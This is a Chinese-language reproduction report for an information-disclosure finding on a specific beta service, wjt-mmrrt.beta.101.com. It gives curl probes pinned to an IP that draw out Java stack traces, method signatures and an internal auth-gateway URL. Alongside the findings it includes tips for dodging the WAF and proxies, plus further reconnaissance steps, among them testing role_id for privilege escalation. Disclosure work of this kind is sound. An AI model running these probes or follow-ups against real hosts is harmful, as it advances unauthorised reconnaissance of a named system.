# wjt-mmrrt 预发布实例：匿名触发业务异常 → Java 栈 / 方法签名 / 内部 UC 网关地址泄露

## 0. 结论与定级
- 现象：预发布（beta）实例上的 Spring MVC 业务服务把底层 `java.lang.Exception` 原样塞进兜底 JSON 响应，
  而该实例的前置 WAF 不剥栈 → 匿名一发 POST 即得到完整调用栈（类名/方法名/源码行号）。
- 泄露内容：业务包结构 `com.nd.mmrrt.{controller,service,util}`、第三方账号登录链路的调用顺序、
  AES-256 解密原语 `com.nd.mmrrt.util.Aes256Util.aesDecodeStr`、鉴权过滤链类名
  `com.nd.gaea.rest.filter.TokenAuthenticationProcessFilter`、内部上游令牌校验地址
  `https://uc-gateway.beta.101.com/v1.1/tokens/{token}/actions/valid`。
- 未取得：任何 access_token / 用户数据 / 权限。定级 low（信息泄露，价值在于给后续路线指路）。
- 关键对照：同端点在生产部署只回 `{"detail":"Message:userId is null ... AppName:mmrrt-wjt"}`，无栈。
  **回显有无差异就是判据**，别把生产实例的无栈响应当成"不存在"。

## 1. 前置
- 出口可达 `43.132.195.205:443`（普通公网即可）。
- 本机若有 mitm/企业代理，必须 `--noproxy '*'`；DNS 可能被边缘改写，用 `--resolve` 钉 IP。
- 零凭据：不需要 Cookie / Authorization / 账号。
- 节奏：单发间隔 ≥4s。同一出口高频触发异常，前置 WAF 可能改为只回短消息，栈就看不到了。

## 2. 复现（三条，任一命中即成立）

### 探针 A —— 业务解密分支（主判据，拿整条调用链）
```bash
curl -sS --noproxy '*' -m 25 \
  --resolve wjt-mmrrt.beta.101.com:443:43.132.195.205 \
  -H 'Content-Type: application/json' \
  -X POST 'https://wjt-mmrrt.beta.101.com/mm/client/tokens/create_by_third_account' \
  -d '{"user_info":"QUJD"}'
```

实测响应（HTTP 500，节选）：
```json
{
  "code": "WAF/INTERNAL_SERVER_ERROR",
  "detail": "Message:解密异常 \r\n Soucommand execution validationAppName:mmrrt-wjt \r\n Stack trace: \r\n java.lang.Exception: 解密异常\n\tat com.nd.mmrrt.util.Aes256Util.aesDecodeStr(Aes256Util.java:105)\n\tat com.nd.mmrrt.service.MMThirdAccountService.decryptUserInfo(MMThirdAccountService.java:104)\n\tat com.nd.mmrrt.service.MMThirdAccountService.checkThirdAccount(MMThirdAccountService.java:81)\n\tat com.nd.uc.thirdauth.proxy.base.service.BaseThirdAccountService.login(BaseThirdAccountService.java:112)\n\tat com.nd.mmrrt.service.MMThirdAccountService.getBindInfo(MMThirdAccountService.java:174)\n\tat com.nd.mmrrt.controller.MMLoginController.getBindInfo(MMLoginController.java:62)"
}
```
读法：`user_info` 是 AES-256 密文（本例 `QUJD` = "ABC" 显然不是合法密文），所以走进解密异常分支；
栈自下而上给出 controller → service → 第三方账号代理基类 → 解密工具类的完整链路。

### 探针 B —— 参数校验分支（拿方法签名 + DTO 类名，第二处泄露面）
```bash
curl -sS --noproxy '*' -m 25 \
  --resolve wjt-mmrrt.beta.101.com:443:43.132.195.205 \
  -H 'Content-Type: application/json' \
  -X POST 'https://wjt-mmrrt.beta.101.com/mm/client/encrypt_user_info' -d '{}'
```

实测响应（HTTP 400，节选）：
```json
{
  "code": "WAF/INVALID_ARGUMENT",
  "detail": "Message:Validation failed for argument at index 0 in method: public java.lang.String com.nd.mmrrt.controller.MMLoginController.encryptUserInfo(com.nd.mmrrt.vo.UserInfoVo) ... org.springframework.web.bind.MethodArgumentNotValidException ..."
}
```
读法：方法签名直接给出入参 DTO `com.nd.mmrrt.vo.UserInfoVo`，据此可推断字段语义（real_name / organization_name / role_id 等）
并直接构造后续请求体。

### 探针 C —— 鉴权过滤链分支（拿内部预发布网关地址）
```bash
curl -sS --noproxy '*' -m 25 \
  --resolve wjt-mmrrt.beta.cn.ndhy.com:443:43.132.195.205 \
  -H 'Content-Type: application/json' \
  -H 'Authorization: MAC id="dummy",nonce="1",mac="0"' \
  -X POST 'https://wjt-mmrrt.beta.cn.ndhy.com/mm/client/encrypt_user_info' \
  -d '{"real_name":"test","organization_name":"test","role_id":"1"}'
```

实测响应（HTTP 401，节选）：
```json
{
  "code": "UC/AUTH_INVALID_TOKEN",
  "detail": "... 远程 REST api \"POST https://uc-gateway.beta.101.com/v1.1/tokens/<REDACTED>/actions/valid\" ... at com.nd.gaea.rest.filter.TokenAuthenticationProcessFilter.authenticate(TokenAuthenticationProcessFilter.java:84)"
}
```
读法：即使令牌是假的，过滤链在报错时也把**上游校验 URL**（含内部网关主机名与版本化路径）和过滤器类名交出来。
该 URL 是预发布 UC 网关的鉴权面，可直接作为下一步侦察入口。

## 3. 判据汇总
| 命中特征 | 含义 |
|---|---|
| `at com.nd.mmrrt.*(Xxx.java:行号)` | 栈泄露成立 |
| `public java.lang.String ...encryptUserInfo(...UserInfoVo)` + `MethodArgumentNotValidException` | 方法签名/DTO 泄露成立 |
| `uc-gateway.<env>.<domain>/v1.1/tokens/.../actions/valid` | 内部网关地址泄露成立 |
| 只回 `Message:userId is null` 无栈 | 打到生产/已剥栈实例，重新定位 beta 主机名 |

## 4. 常见失败原因
1. **走代理**：出现 502 / 0 字节 / TLS 握手失败 —— 加 `--noproxy '*'`，必要时 `--resolve` 直连源站 IP。
2. **打错环境**：生产同端点无栈，看起来"什么都没有"。本现象只存在于 beta/预发布部署。
3. **路径前缀错**：不是 `/mm/client/*` 会落到 404 或静态首页；前缀从前端 bundle 或同族接口清单确认。
4. **高频被打收敛**：越打栈越短，先停 10 分钟或换出口，再单发复测。
5. **把 401 UC/AUTH_INVALID_TOKEN 当失败**：这恰是探针 C 想要的证据，说明鉴权在跑且泄露了上游地址。

## 5. 后续可延伸（本次未做）
- 用探针 B 泄露的 DTO 字段构造完整 `UserInfoVo`，观察是否存在字段级越权/角色参数 `role_id` 可控。
- 用探针 C 暴露的 `uc-gateway.beta.*` 做独立鉴权面测绘（令牌校验、CORS、错误体）。
- `Aes256Util.aesDecodeStr` 只说明"用什么解"；若要真正解密，还需密钥来源（配置泄露/前端硬编码/同族服务），
  没有密钥前不要把它当成可利用点。
